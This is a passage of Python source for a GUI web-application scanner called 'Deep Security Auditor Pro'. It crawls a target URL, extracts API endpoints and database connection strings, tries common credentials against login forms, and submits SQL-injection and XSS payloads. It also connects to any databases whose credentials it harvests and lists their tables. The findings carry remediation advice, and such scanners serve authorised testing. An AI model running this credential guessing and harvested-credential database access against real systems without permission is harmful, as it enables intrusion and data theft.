        scripts = soup.find_all('script', src=True)
        for script in scripts:
            src = script.get('src', '')
            if '/api' in src or '/rest' in src or '/v1' in src or '/v2' in src:
                endpoint = Endpoint(
                    url=urljoin(url, src),
                    method="LOAD"
                )
                if endpoint not in self.endpoints:
                    self.endpoints.append(endpoint)
        
        # From JavaScript patterns
        patterns = [
            r'(?:fetch|axios|request)\([\'"]([^\'"]+)[\'"]',
            r'\.get\([\'"]([^\'"]+)[\'"]',
            r'\.post\([\'"]([^\'"]+)[\'"]',
            r'\.put\([\'"]([^\'"]+)[\'"]',
            r'\.delete\([\'"]([^\'"]+)[\'"]',
            r'XMLHttpRequest\(\).*open\(["\'](\w+)["\'](?:,\s*)?["\']([^"\']+)',
            r'url:\s*["\']([^"\']+)["\']',
            r'endpoint:\s*["\']([^"\']+)["\']',
            r'baseURL:\s*["\']([^"\']+)["\']',
        ]
        
        for pattern in patterns:
            matches = re.findall(pattern, content, re.I)
            for match in matches:
                if isinstance(match, tuple):
                    endpoint_url = match[-1] if len(match) > 1 else match[0]
                    method = match[0].upper() if len(match) > 1 and match[0].upper() in ['GET', 'POST', 'PUT', 'DELETE'] else 'GET'
                else:
                    endpoint_url = match
                    method = 'GET'
                
                full_url = urljoin(url, endpoint_url)
                endpoint = Endpoint(
                    url=full_url,
                    method=method
                )
                if endpoint not in self.endpoints:
                    self.endpoints.append(endpoint)
                    self.log(f"🔌 Endpoint: {method} {full_url}", "INFO")

    def _extract_database_credentials(self, url: str, content: str):
        """Extract database connection strings"""
        db_patterns = {
            'PostgreSQL': [
                r'(?:postgresql|postgres)://([^:]+):([^@]+)@([^/:]+):?(\d+)?/?(\w+)?',
            ],
            'MySQL': [
                r'(?:mysql|mariadb)://([^:]+):([^@]+)@([^/:]+):?(\d+)?/?(\w+)?',
            ],
            'MongoDB': [
                r'(?:mongodb|mongodb\+srv)://([^:]+):([^@]+)@([^\/]+)/?(\w+)?',
            ],
            'Redis': [
                r'redis://([^:]*):?([^@]*)?@?([^/:]+):?(\d+)?',
            ],
            'SQLServer': [
                r'(?:sqlserver|mssql)://([^:]+):([^@]+)@([^/:]+):?(\d+)?/?(\w+)?',
            ],
        }
        
        for db_type, patterns in db_patterns.items():
            for pattern in patterns:
                matches = re.findall(pattern, content, re.I)
                for match in matches:
                    match_list = list(match)
                    
                    # Determine fields based on database type
                    if db_type == 'PostgreSQL':
                        db = Database(
                            type=db_type,
                            user=match_list[0],
                            password=match_list[1],
                            host=match_list[2],
                            port=match_list[3] if len(match_list) > 3 and match_list[3] else '5432',
                            database=match_list[4] if len(match_list) > 4 and match_list[4] else 'postgres',
                            source=url
                        )
                    elif db_type == 'MySQL':
                        db = Database(
                            type=db_type,
                            user=match_list[0],
                            password=match_list[1],
                            host=match_list[2],
                            port=match_list[3] if len(match_list) > 3 and match_list[3] else '3306',
                            database=match_list[4] if len(match_list) > 4 and match_list[4] else 'mysql',
                            source=url
                        )
                    elif db_type == 'MongoDB':
                        db = Database(
                            type=db_type,
                            user=match_list[0],
                            password=match_list[1],
                            host=match_list[2],
                            port='27017',
                            database=match_list[3] if len(match_list) > 3 else 'unknown',
                            source=url
                        )
                    elif db_type == 'Redis':
                        db = Database(
                            type=db_type,
                            user=match_list[0] or 'default',
                            password=match_list[1] or '',
                            host=match_list[2],
                            port=match_list[3] if len(match_list) > 3 else '6379',
                            database='0',
                            source=url
                        )
                    else:
                        continue
                    
                    self.databases.append(db)
                    vuln = Vulnerability(
                        type="Database Credentials Exposure",
                        severity="critical",
                        title=f"{db_type} Credentials Found",
                        description=f"{db_type} connection string exposed at {url}",
                        remediation="Never hardcode credentials. Use environment variables or secrets management.",
                        source=url,
                        cwe_id="CWE-798",
                        cvss_score=9.8
                    )
                    self.vulnerabilities.append(vuln)
                    self.log(f"🚨 DATABASE: {db_type} @ {db.host}", "CRITICAL")

    def _detect_information_disclosure(self, url: str, content: str, headers: Dict):
        """Detect information disclosure vulnerabilities"""
        # Check for stack traces
        error_patterns = [
            (r'SQLSyntaxErrorException', 'MySQL SQL Error Disclosure'),
            (r'SQLException', 'SQL Error Disclosure'),
            (r'Traceback \(most recent call last\)', 'Python Stack Trace'),
            (r'at\s+[\w\.]+\([\w\.]+\.java:\d+\)', 'Java Stack Trace'),
            (r'in\s+\<eval\>\(line \d+\)', 'JavaScript Error'),
            (r'Warning:\s+[^=]+ on line \d+', 'PHP Warning'),
            (r'Fatal error:', 'PHP Fatal Error'),
            (r'Exception in thread', 'Runtime Exception'),
            (r'System\.OutOfMemoryException', '.NET Exception'),
        ]
        
        for pattern, title in error_patterns:
            if re.search(pattern, content, re.I):
                vuln = Vulnerability(
                    type="Information Disclosure",
                    severity="medium",
                    title=title,
                    description=f"Detailed error message exposed at {url}",
                    remediation="Implement custom error pages. Disable detailed errors in production.",
                    source=url,
                    cwe_id="CWE-200"
                )
                self.vulnerabilities.append(vuln)
                self.log(f"⚠️ Info Disclosure: {title} at {url}", "WARNING")
                break
        
        # Check for debugging endpoints
        debug_indicators = ['/debug', '/debugger', '/?debug=true', '/?mode=debug', 
                          '/actuator', '/actuator/health', '/actuator/env',
                          '/swagger', '/h2-console', '/web-console']
        
        for indicator in debug_indicators:
            if indicator in url:
                vuln = Vulnerability(
                    type="Information Disclosure",
                    severity="high",
                    title="Debug/Admin Endpoint Exposed",
                    description=f"Debug or admin endpoint {indicator} is accessible",
                    remediation="Disable debug mode in production. Restrict access to admin endpoints.",
                    source=url,
                    cwe_id="CWE-489"
                )
                self.vulnerabilities.append(vuln)
                self.log(f"🚨 DEBUG ENDPOINT: {indicator}", "CRITICAL")

    # =========================================================================
    # DISCOVERY METHODS
    # =========================================================================
    
    def _discover_subdomains(self):
        """Discover subdomains"""
        common_subdomains = [
            'www', 'api', 'admin', 'dev', 'test', 'staging', 'prod',
            'blog', 'forum', 'shop', 'store', 'mail', 'webmail', 'smtp',
            'ftp', 'cdn', 'static', 'assets', 'images', 'img', 'video',
            'secure', 'login', 'auth', 'oauth', 'sso', 'idp', 'vpn',
            'internal', 'intranet', 'extranet', 'mobile', 'm', 'app',
            'demo', 'sandbox', 'backup', 'git', 'gitlab', 'github',
            'jenkins', 'ci', 'build', 'jira', 'confluence', 'wiki'
        ]
        
        self.log("🔍 Discovering subdomains...", "INFO")
        
        for subdomain in common_subdomains:
            if self.stop_scan:
                break
            
            full_domain = f"{subdomain}.{self.domain}"
            try:
                ip = socket.gethostbyname(full_domain)
                self.subdomains.add(f"{full_domain} ({ip})")
                self.log(f"✅ Subdomain: {full_domain} -> {ip}", "INFO")
            except:
                pass

    def _enumerate_directories(self):
        """Enumerate common directories"""
        common_dirs = [
            '/admin', '/administrator', '/admin/login', '/admin.php', '/admin.html',
            '/login', '/login.php', '/dashboard', '/cp', '/control',
            '/wp-admin', '/wp-login.php', '/xmlrpc.php',
            '/.git', '/.svn', '/.env', '/.htaccess',
            '/api', '/api-docs', '/swagger', '/v1', '/v2',
            '/phpmyadmin', '/pma', '/myadmin',
            '/backup', '/backups', '/ staging', '/old', '/test',
            '/debug', '/debugger', '/?debug=true',
            '/server-status', '/server-info', '/status',
            '/actuator', '/actuator/health', '/h2-console',
            '/manager', '/management', '/console',
        ]
        
        self.log("🔍 Enumerating directories...", "INFO")
        
        for path in common_dirs:
            if self.stop_scan:
                break
            
            check_url = f"{self.base_url.rstrip('/')}{path}"
            try:
                resp = self.session_manager.request_with_retry("GET", check_url)
                if resp and resp.status_code in [200, 301, 302, 403]:
                    self.directories.add(check_url)
                    status = resp.status_code
                    self.log(f"✅ Directory: {check_url} [{status}]", "INFO")
            except:
                pass

    # =========================================================================
    # TESTING METHODS
    # =========================================================================
    
    def _test_all_forms(self):
        """Test all discovered forms for vulnerabilities"""
        for form in self.forms[:15]:
            if self.stop_scan:
                break
            
            self.log(f"🧪 Testing form: {form.url}", "INFO")
            
            # Test login forms
            if any(kw in form.url.lower() for kw in ['login', 'auth', 'signin']):
                self._test_login_form(form)
            
            # Test SQL injection bypass
            self._test_sqli_form_bypass(form)
            
            # Test XSS in forms
            self._test_xss_form_injection(form)
            
            # Test CSRF
            self._test_csrf_protection(form)
            
            # Test parameter pollution
            self._test_parameter_pollution(form)

    def _test_login_form(self, form: Form):
        """Test login form with credentials"""
        username_field = None
        password_field = None
        
        for field in form.fields:
            name = field['name'].lower()
            if any(kw in name for kw in ['user', 'email', 'login', 'username', 'name']) and not username_field:
                username_field = field['name']
            if any(kw in name for kw in ['pass', 'pwd', 'password']) and not password_field:
                password_field = field['name']
        
        if not username_field or not password_field:
            return
        
        for username, password in self.common_credentials[:10]:
            if self.stop_scan:
                break
            
            try:
                data = {
                    username_field: username,
                    password_field: password
                }
                
                # Add CSRF token if available
                if form.csrf_token_field:
                    data[form.csrf_token_field] = form.csrf_token_value
                
                resp = self.session_manager.request_with_retry(
                    form.method, form.url, 
                    data=data if form.method == 'POST' else None,
                    params=data if form.method == 'GET' else None
                )
                
                if resp:
                    # Check for successful login
                    success_indicators = ['dashboard', 'welcome', 'logout', 'profile', 'home']
                    error_indicators = ['invalid', 'incorrect', 'failed', 'error', 'wrong']
                    
                    is_success = any(ind in resp.text.lower() for ind in success_indicators)
                    is_error = any(ind in resp.text.lower() for ind in error_indicators)
                    
                    # Check for redirect
                    if resp.status_code in [301, 302]:
                        location = resp.headers.get('Location', '')
                        if location and 'login' not in location.lower():
                            is_success = True
                    
                    if is_success and not is_error:
                        form.vulnerable = True
                        vuln = Vulnerability(
                            type="Weak Authentication",
                            severity="critical",
                            title="Default Credentials Accepted",
                            description=f"Login form accepted: {username}/{password}",
                            remediation="Disable default credentials. Enforce strong password policy.",
                            source=form.url,
                            cwe_id="CWE-307",
                            cvss_score=9.8,
                            payload=f"{username}/{password}"
                        )
                        self.vulnerabilities.append(vuln)
                        self.log(f"🚨 DEFAULT LOGIN: {username}/{password} at {form.url}", "CRITICAL")
                        return
            except:
                pass

    def _test_sqli_form_bypass(self, form: Form):
        """Test form for SQL injection bypass"""
        for field in form.fields[:3]:
            field_name = field['name']
            if not field_name:
                continue
            
            for payload in self.sqli_payloads[:5]:
                if self.stop_scan:
                    break
                
                try:
                    data = {field_name: payload}
                    
                    # Add other fields with dummy values
                    for other_field in form.fields:
                        if other_field['name'] and other_field['name'] != field_name:
                            data[other_field['name']] = other_field.get('value', 'test')
                    
                    resp = self.session_manager.request_with_retry(
                        form.method, form.url,
                        data=data if form.method == 'POST' else None,
                        params=data if form.method == 'GET' else None
                    )
                    
                    if resp:
                        # Check for SQL error indicators
                        sql_errors = [
                            'sql syntax', 'mysql', 'postgresql', 'oracle',
                            'sqlite', 'sqlserver', 'microsoft sql',
                            'ora-', 'mysql_', 'pg_', 'syntax error',
                            'unterminated', 'quoted string'
                        ]
                        
                        if any(err in resp.text.lower() for err in sql_errors):
                            form.bypass_successful = True
                            vuln = Vulnerability(
                                type="SQL Injection",
                                severity="critical",
                                title="SQLi Form Bypass",
                                description=f"SQL injection successful at {form.url}",
                                remediation="Use parameterized queries. Sanitize input.",
                                source=form.url,
                                cwe_id="CWE-89",
                                cvss_score=9.8,
                                payload=payload,
                                response_snippet=resp.text[:200]
                            )
                            self.vulnerabilities.append(vuln)
                            self.log(f"🚨 SQLi BYPASS: {payload} at {form.url}", "CRITICAL")
                            return
                except:
                    pass

    def _test_xss_form_injection(self, form: Form):
        """Test form for XSS vulnerabilities"""
        for field in form.fields[:3]:
            field_name = field['name']
            if not field_name or field.get('type') == 'hidden':
                continue
            
            for payload in self.xss_payloads[:3]:
                if self.stop_scan:
                    break
                
                try:
                    data = {field_name: payload}
                    
                    for other_field in form.fields:
                        if other_field['name'] and other_field['name'] != field_name:
                            data[other_field['name']] = 'test'
                    
                    resp = self.session_manager.request_with_retry(
                        form.method, form.url,
                        data=data if form.method == 'POST' else None,
                        params=data if form.method == 'GET' else None
                    )
                    
                    if resp and payload in resp.text:
                        vuln = Vulnerability(
                            type="Cross-Site Scripting",
                            severity="high",
                            title="XSS Vulnerability",
                            description=f"XSS payload reflected at {form.url}",
                            remediation="HTML-encode user input. Use CSP headers.",
                            source=form.url,
                            cwe_id="CWE-79",
                            cvss_score=7.5,
                            payload=payload
                        )
                        self.vulnerabilities.append(vuln)
                        self.log(f"🚨 XSS VULN: {payload[:30]} at {form.url}", "CRITICAL")
                        return
                except:
                    pass

    def _test_csrf_protection(self, form: Form):
        """Test CSRF protection"""
        if not form.has_csrf:
            vuln = Vulnerability(
                type="CSRF Vulnerability",
                severity="medium",
                title="Missing CSRF Protection",
                description=f"Form at {form.url} lacks CSRF token",
                remediation="Implement anti-CSRF tokens for all state-changing operations.",
                source=form.url,
                cwe_id="CWE-352"
            )
            self.vulnerabilities.append(vuln)
            self.log(f"⚠️ CSRF: No protection at {form.url}", "WARNING")

    def _test_parameter_pollution(self, form: Form):
        """Test for parameter pollution vulnerabilities"""
        for field in form.fields[:2]:
            field_name = field['name']
            if not field_name:
                continue
            
            try:
                # Send duplicate parameters
                data = f"{field_name}=value1&{field_name}=value2"
                
                resp = self.session_manager.request_with_retry(
                    form.method, form.url,
                    data=data if form.method == 'POST' else None
                )
                
                if resp and 'value1' in resp.text and 'value2' in resp.text:
                    vuln = Vulnerability(
                        type="HTTP Parameter Pollution",
                        severity="low",
                        title="Parameter Pollution Possible",
                        description=f"Multiple {field_name} parameters accepted",
                        remediation="Validate and use only the first (or last) parameter value.",
                        source=form.url,
                        cwe_id="CWE-88"
                    )
                    self.vulnerabilities.append(vuln)
            except:
                pass

    def _test_session_management(self):
        """Test session management security"""
        self.log("🔍 Testing session management...", "INFO")
        
        # Test session fixation
        test_session_id = hashlib.md5(str(random.random()).encode()).hexdigest()
        
        # Make initial request
        resp1 = self.session_manager.request_with_retry("GET", self.base_url)
        if not resp1:
            return
        
        # Check for session cookies
        cookies = resp1.cookies
        for cookie_name, cookie in cookies.items():
            cookie_info = f"Cookie: {cookie_name}"
            
            # Check cookie security flags
            if hasattr(cookie, 'has_nonstandard_attr'):
                if not hasattr(cookie, 'secure') or not cookie.secure:
                    vuln = Vulnerability(
                        type="Session Management",
                        severity="medium",
                        title="Insecure Cookie",
                        description=f"Cookie {cookie_name} missing Secure flag",
                        remediation="Set Secure flag on session cookies.",
                        source=self.base_url,
                        cwe_id="CWE-614"
                    )
                    self.vulnerabilities.append(vuln)
                    self.log(f"⚠️ INSECURE COOKIE: {cookie_name}", "WARNING")
                
                if not hasattr(cookie, 'httponly') or not cookie.httponly:
                    vuln = Vulnerability(
                        type="Session Management",
                        severity="medium",
                        title="XSS Accessible Cookie",
                        description=f"Cookie {cookie_name} missing HttpOnly flag",
                        remediation="Set HttpOnly flag on session cookies.",
                        source=self.base_url,
                        cwe_id="CWE-79"
                    )
                    self.vulnerabilities.append(vuln)
                    self.log(f"⚠️ COOKIE NOT HTTPONLY: {cookie_name}", "WARNING")

    def _test_database_connections(self):
        """Test discovered database connections"""
        self.log(f"🧪 Testing {len(self.databases)} database connections...", "INFO")
        
        for db in self.databases[:10]:
            if self.stop_scan:
                break
            
            try:
                if db.type == 'PostgreSQL':
                    conn_str = f"postgresql://{db.user}:{db.password}@{db.host}:{db.port}/{db.database}"
                elif db.type == 'MySQL':
                    conn_str = f"mysql+pymysql://{db.user}:{db.password}@{db.host}:{db.port}/{db.database}"
                elif db.type == 'MongoDB':
                    conn_str = f"mongodb://{db.user}:{db.password}@{db.host}:27017/{db.database}"
                else:
                    continue
                
                engine = create_engine(conn_str, connect_args={'connect_timeout': 5})
                with engine.connect() as conn:
                    inspector = inspect(engine)
                    tables = inspector.get_table_names()
                    
                    db.valid = True
                    db.tables = tables
                    db.table_count = len(tables)
                    
                    # Get row counts
                    for table in tables[:10]:
                        try:
                            result = conn.execute(text(f"SELECT COUNT(*) FROM {table}"))
                            count = result.scalar()
                            db.row_counts[table] = count
                        except:
                            pass
                    
                    self.log(f"✅ DB VALID: {db.type} @ {db.host} ({len(tables)} tables)", "SUCCESS")
                    
                    vuln = Vulnerability(
                        type="Exposed Database",
                        severity="critical",
                        title=f"Direct {db.type} Access",
                        description=f"Database at {db.host} is directly accessible. {len(tables)} tables found.",
                        remediation="Restrict database access. Use network segmentation and firewalls.",
                        source=db.source,
                        cwe_id="CWE-306",
                        cvss_score=10.0
                    )
                    self.vulnerabilities.append(vuln)
                    self.log(f"🚨 DATABASE ACCESSIBLE: {db.type} @ {db.host}", "CRITICAL")
                    
            except Exception as e:
                db.valid = False
                self.log(f"❌ DB Failed: {db.type} @ {db.host} - {str(e)[:50]}", "ERROR")

    def _test_endpoints(self):
        """Test discovered API endpoints"""
        self.log(f"🧪 Testing {len(self.endpoints)} endpoints...", "INFO")
        
        for endpoint in self.endpoints[:20]:
            if self.stop_scan:
                break
            
            try:
                resp = self.session_manager.request_with_retry(endpoint.method, endpoint.url)
                
                if resp:
                    # Check for auth requirements
                    if resp.status_code == 401:
                        vuln = Vulnerability(
                            type="Authentication",
                            severity="low",
                            title="Endpoint Requires Authentication",
                            description=f"Endpoint {endpoint.url} returns 401",
                            remediation="Ensure authentication is properly implemented.",
                            source=endpoint.url,
                            cwe_id="CWE-306"
                        )
                        self.vulnerabilities.append(vuln)
                    
                    # Check for rate limiting
                    if 'Retry-After' in resp.headers or 'X-RateLimit' in resp.headers:
                        endpoint.has_rate_limit = True
                    
                    # Check for information disclosure in response
                    error_indicators = ['error', 'exception', 'traceback', 'stack', 'sql']
                    if any(ind in resp.text.lower() for ind in error_indicators):
                        vuln = Vulnerability(
                            type="Information Disclosure",
                            severity="medium",
                            title="API Error Disclosure",
                            description=f"Endpoint {endpoint.url} leaks error information",
                            remediation="Implement proper error handling in API.",
                            source=endpoint.url,
                            cwe_id="CWE-200"
                        )
                        self.vulnerabilities.append(vuln)
                        
            except:
                pass

    def _test_cors(self):
        """Test CORS configuration"""
        self.log("🔍 Testing CORS configuration...", "INFO")
        
        try:
            resp = self.session_manager.request_with_retry(
                "OPTIONS", self.base_url,
                headers={
                    'Origin': 'https://evil.com',
                    'Access-Control-Request-Method': 'GET',
                    'Access-Control-Request-Headers': 'X-Custom-Header'
                }
            )
            
            if resp:
                cors_headers = {
                    'Access-Control-Allow-Origin': resp.headers.get('Access-Control-Allow-Origin', ''),
                    'Access-Control-Allow-Credentials': resp.headers.get('Access-Control-Allow-Credentials', ''),
                }
                
                # Check for permissive CORS
                if cors_headers['Access-Control-Allow-Origin'] == '*':
                    vuln = Vulnerability(
                        type="CORS Misconfiguration",
                        severity="medium",
                        title="Wildcard CORS Policy",
                        description=f"Server allows all origins: Access-Control-Allow-Origin: *",
                        remediation="Don't use wildcard (*) in production. Specify allowed origins.",
                        source=self.base_url,
                        cwe_id="CWE-942"
                    )
                    self.vulnerabilities.append(vuln)
                    self.log(f"⚠️ CORS: Wildcard origin at {self.base_url}", "WARNING")
                
                # Check for credentials with wildcard
                if cors_headers['Access-Control-Allow-Origin'] == '*' and cors_headers['Access-Control-Allow-Credentials'] == 'true':
                    vuln = Vulnerability(
                        type="CORS Misconfiguration",
                        severity="high",
                        title="CORS Allows Credentials with Wildcard",
                        description=f"Server allows credentials with wildcard origin",
                        remediation="Never use 'Access-Control-Allow-Credentials: true' with wildcard origin.",
                        source=self.base_url,
                        cwe_id="CWE-942",
                        cvss_score=7.5
                    )
                    self.vulnerabilities.append(vuln)
                    self.log(f"🚨 CORS: Credentials + Wildcard at {self.base_url}", "CRITICAL")
                    
        except:
            pass

    def _test_ssl_tls(self):
        """Test SSL/TLS configuration"""
        if not self.base_url.startswith('https://'):
            return
        
        self.log("🔍 Testing SSL/TLS configuration...", "INFO")
        
        try:
            hostname = urlparse(self.base_url).netloc
            port = 443
            
            context = ssl.create_default_context()
            context.check_hostname = True
            context.verify_mode = ssl.CERT_REQUIRED
            
            with socket.create_connection((hostname, port), timeout=10) as sock:
                with context.wrap_socket(sock, server_hostname=hostname) as ssock:
                    cert = ssock.getpeercert(binary_form=True)
                    cipher = ssock.cipher()
                    
                    # Check certificate expiry
                    from OpenSSL import crypto
                    x509 = crypto.load_certificate(crypto.FILETYPE_ASN1, cert)
                    cert_expiry = datetime.strptime(
                        x509.get_notAfter().decode('ascii'), '%Y%m%d%H%M%SZ'
                    )
                    
                    days_until_expiry = (cert_expiry - datetime.now()).days
                    
                    if days_until_expiry < 30:
                        vuln = Vulnerability(
                            type="SSL/TLS",
                            severity="medium",
                            title="Certificate Expiring Soon",
                            description=f"SSL certificate expires in {days_until_expiry} days",
                            remediation="Renew SSL certificate before expiry.",
                            source=self.base_url,
                            cwe_id="CWE-324"
                        )
                        self.vulnerabilities.append(vuln)
                    
                    # Check for weak ciphers
                    if cipher:
                        cipher_strength = cipher[2]
                        if cipher_strength < 128:
                            vuln = Vulnerability(
                                type="SSL/TLS",
                                severity="high",
                                title="Weak Cipher Suite",
                                description=f"Server supports weak cipher: {cipher[0]}",
                                remediation="Disable weak ciphers. Use TLS 1.2 or higher with strong ciphers.",
                                source=self.base_url,
                                cwe_id="CWE-326"
                            )
                            self.vulnerabilities.append(vuln)
                            self.log(f"🚨 WEAK CIPHER: {cipher[0]} at {self.base_url}", "CRITICAL")
                    
                    # Check TLS version
                    if ssock.version() and ssock.version() < 'TLSv1.2':
                        vuln = Vulnerability(
                            type="SSL/TLS",
                            severity="high",
                            title="Outdated TLS Version",
                            description=f"Server uses {ssock.version()}, should use TLS 1.2+",
                            remediation="Disable older TLS versions. Use TLS 1.2 or 1.3 only.",
                            source=self.base_url,
                            cwe_id="CWE-326"
                        )
                        self.vulnerabilities.append(vuln)
                        self.log(f"🚨 OUTDATED TLS: {ssock.version()} at {self.base_url}", "CRITICAL")
                        
        except Exception as e:
            self.log(f"⚠️ SSL check error: {str(e)[:50]}", "WARNING")

    def _test_http_headers_comprehensive(self):
        """Comprehensive HTTP header security testing"""
        self.log("🔍 Analyzing HTTP headers...", "INFO")
        
        try:
            resp = self.session_manager.request_with_retry("GET", self.base_url)
            if not resp:
                return
            
            headers = resp.headers
            
            # Check for information disclosure in headers
            server_header = headers.get('Server', '')
            if server_header:
                # Check if server version is disclosed
                version_patterns = [
                    r'Apache/[\d.]+', r'nginx/[\d.]+', r'Redis/[\d.]+',
                    r'PHP/[\d.]+', r'Express/[\d.]+'
                ]
                
                for pattern in version_patterns:
                    if re.search(pattern, server_header, re.I):
                        vuln = Vulnerability(
                            type="Information Disclosure",
                            severity="low",
                            title="Server Version Disclosed",
                            description=f"Server header reveals version: {server_header}",
                            remediation="Configure server to hide version information.",
                            source=self.base_url,
                            cwe_id="CWE-200"
                        )
                        self.vulnerabilities.append(vuln)
                        break
            
            # Check X-Powered-By
            powered_by = headers.get('X-Powered-By', '')
            if powered_by:
                vuln = Vulnerability(
                    type="Information Disclosure",
                    severity="low",
                    title="Technology Stack Disclosed",
                    description=f"X-Powered-By reveals: {powered_by}",
                    remediation="Remove or hide X-Powered-By header.",
                    source=self.base_url,
                    cwe_id="CWE-200"
                )
                self.vulnerabilities.append(vuln)
            
            # Check for cache control
            cache_control = headers.get('Cache-Control', '')
            if 'no-store' not in cache_control.lower():
                vuln = Vulnerability(
                    type="Information Disclosure",
                    severity="low",
                    title="Inadequate Cache Control",
                    description="Sensitive data may be cached by browsers",
                    remediation="Set Cache-Control: no-store, no-cache, must-revalidate",
                    source=self.base_url,
                    cwe_id="CWE-525"
                )
                self.vulnerabilities.append(vuln)
                
        except Exception as e:
            self.log(f"⚠️ Header analysis error: {str(e)[:50]}", "WARNING")

    def _analyze_all_sources(self):
        """Analyze all discovered links"""
        self.log(f"🔎 Analyzing {len(self.links)} discovered sources...", "INFO")
        
        for url in list(self.links)[:30]:
            if self.stop_scan:
                break
            
            try:
                resp = self.session_manager.request_with_retry("GET", url)
                if resp:
                    self._scan_page(url, resp, BeautifulSoup(resp.text, 'html.parser'))
            except Exception as e:
                self.stats.errors += 1
                self.log(f"⚠️ Analysis error on {url}: {str(e)[:50]}", "WARNING")

    def _generate_summary(self):
        """Generate scan summary"""
        duration = self.stats.end_time - self.stats.start_time
        
        severity_counts = {
            'critical': sum(1 for v in self.vulnerabilities if v.severity == 'critical'),
            'high': sum(1 for v in self.vulnerabilities if v.severity == 'high'),
            'medium': sum(1 for v in self.vulnerabilities if v.severity == 'medium'),
            'low': sum(1 for v in self.vulnerabilities if v.severity == 'low'),
        }
        
        summary = f"""
╔════════════════════════════════════════════════════════════════════╗
║                  DEEP SECURITY AUDIT SUMMARY                        ║
╠════════════════════════════════════════════════════════════════════╣
║ ⏱️  Scan Duration:         {duration:.1f} seconds
║ 🌐 URLs Scanned:           {len(self.scanned_urls)}
║ 📡 Requests Sent:          {self.stats.requests_sent}
║ 💾 Data Received:           {self.stats.bytes_received / 1024:.1f} KB
║ ❌ Errors:                 {self.stats.errors}
╠════════════════════════════════════════════════════════════════════╣
║                    VULNERABILITIES FOUND                            ║
╠════════════════════════════════════════════════════════════════════╣
║ 🚨 CRITICAL:              {severity_counts['critical']:3d}
║ 🔴 HIGH:                  {severity_counts['high']:3d}
║ 🟡 MEDIUM:                {severity_counts['medium']:3d}
║ 🟢 LOW:                   {severity_counts['low']:3d}
║ 📊 TOTAL:                 {len(self.vulnerabilities):3d}
╠════════════════════════════════════════════════════════════════════╣
║                    OTHER FINDINGS                                   ║
╠════════════════════════════════════════════════════════════════════╣
║ 💾 Data Leaks:             {sum(len(v) for v in self.leaks.values()):3d}
║ 🔐 Forms:                 {len(self.forms):3d}
║ 🔌 API Endpoints:         {len(self.endpoints):3d}
║ 🗄️ Databases Found:       {len(self.databases):3d}
║ ✅ Valid DBs:             {sum(1 for db in self.databases if db.valid):3d}
║ 🌐 Subdomains:            {len(self.subdomains):3d}
║ 📁 Directories:           {len(self.directories):3d}
╚════════════════════════════════════════════════════════════════════╝
"""
        self.log(summary, "SUCCESS")

# ============================================================================
# ENHANCED GUI APPLICATION
# ============================================================================

class DataInspectorApp(ctk.CTk):
    """Enhanced GUI application with modern design and better UX"""
    
    def __init__(self):
        super().__init__()
        
        self.title("🛡️ DEEP SECURITY AUDITOR PRO v2.0")
        self.geometry("1600x1000")
        
        # Initialize auditor
        self.auditor = SecurityAuditor()
        self.auditor.callback = self.log_message
        
        # Progress tracking
        self.scan_progress = 0
        self.is_scanning = False
        
        # Configure layout
        self._setup_layout()
        self._setup_sidebar()
        self._setup_tabs()
        
    def _setup_layout(self):
        """Configure main layout"""
        self.grid_columnconfigure(1, weight=1)
        self.grid_rowconfigure(0, weight=1)
        
    def _setup_sidebar(self):
        """Setup sidebar with scrollbar"""
        # Create main sidebar container
        self.sidebar = ctk.CTkFrame(self, width=320, corner_radius=0, fg_color="#1a1a1a")
        self.sidebar.pack(side="left", fill="both")
        
        # Create canvas for scrolling
        self.sidebar_canvas = tk.Canvas(
            self.sidebar,
            bg="#1a1a1a",
            highlightthickness=0,
            width=350
        )
        self.sidebar_canvas.pack(side="left", fill="both", expand=True)
        
        # Add scrollbar
        self.sidebar_scrollbar = ctk.CTkScrollbar(
            self.sidebar,
            orientation="vertical",
            command=self.sidebar_canvas.yview,
            width=12
        )
        self.sidebar_scrollbar.pack(side="right", fill="y")
        
        # Configure canvas scrolling
        self.sidebar_canvas.configure(yscrollcommand=self.sidebar_scrollbar.set)
        
        # Create scrollable frame
        self.sidebar_frame = ctk.CTkFrame(self.sidebar_canvas, fg_color="#1a1a1a")
        self.sidebar_frame.bind(
            "<Configure>",
            lambda e: self.sidebar_canvas.configure(scrollregion=self.sidebar_canvas.bbox("all"))
        )
        
        # Add window to canvas
        self.sidebar_canvas.create_window((0, 0), window=self.sidebar_frame, anchor="nw")
        
        # Mouse wheel scrolling
        def _on_mousewheel(event):
            self.sidebar_canvas.yview_scroll(int(-1 * (event.delta / 120)), "units")
        
        self.sidebar_canvas.bind_all("<MouseWheel>", _on_mousewheel)
        
        # ======= SIDEBAR CONTENT =======
        
        # Header
        header_frame = ctk.CTkFrame(self.sidebar_frame, fg_color="transparent")
        header_frame.pack(fill="x", padx=15, pady=(20, 10))
        
        ctk.CTkLabel(
            header_frame, 
            text="🛡️ DEEP AUDITOR PRO",
            font=ctk.CTkFont(size=20, weight="bold"),
            text_color="#4ade80"
        ).pack(anchor="w")
        
        ctk.CTkLabel(
            header_frame,
            text="v2.0 - Advanced Security Scanner",
            font=ctk.CTkFont(size=10),
            text_color="gray"
        ).pack(anchor="w")
        
        # URL Input Section
        url_section = ctk.CTkFrame(self.sidebar_frame, fg_color="transparent")
        url_section.pack(fill="x", padx=15, pady=5)
        
        ctk.CTkLabel(url_section, text="🎯 Target URL:", anchor="w",
                    font=ctk.CTkFont(weight="bold")).pack(anchor="w", pady=(10, 5))
        
        self.url_entry = ctk.CTkEntry(
            url_section,
            placeholder_text="https://target.com",
            height=40,
            font=ctk.CTkFont(size=12)
        )
        self.url_entry.pack(fill="x", pady=5)
        
        # Scan Depth
        depth_section = ctk.CTkFrame(self.sidebar_frame, fg_color="transparent")
        depth_section.pack(fill="x", padx=15, pady=5)
        
        ctk.CTkLabel(depth_section, text="📊 Scan Depth:", anchor="w",
                    font=ctk.CTkFont(weight="bold")).pack(anchor="w", pady=(10, 5))
        
        self.depth_slider = ctk.CTkSlider(
            depth_section, from_=1, to=5, number_of_steps=4,
            command=self._update_depth_label
        )
        self.depth_slider.set(2)
        self.depth_slider.pack(fill="x", pady=5)
        
        self.depth_label = ctk.CTkLabel(depth_section, text="Depth: 2", text_color="gray")
        self.depth_label.pack(anchor="w")
        
        # Buttons Frame
        buttons_frame = ctk.CTkFrame(self.sidebar_frame, fg_color="transparent")
        buttons_frame.pack(fill="x", padx=15, pady=15)
        
        self.scan_button = ctk.CTkButton(
            buttons_frame,
            text="▶️ START DEEP SCAN",
            command=self.start_scan,
            fg_color="#1f538d",
            hover_color="#14375e",
            height=45,
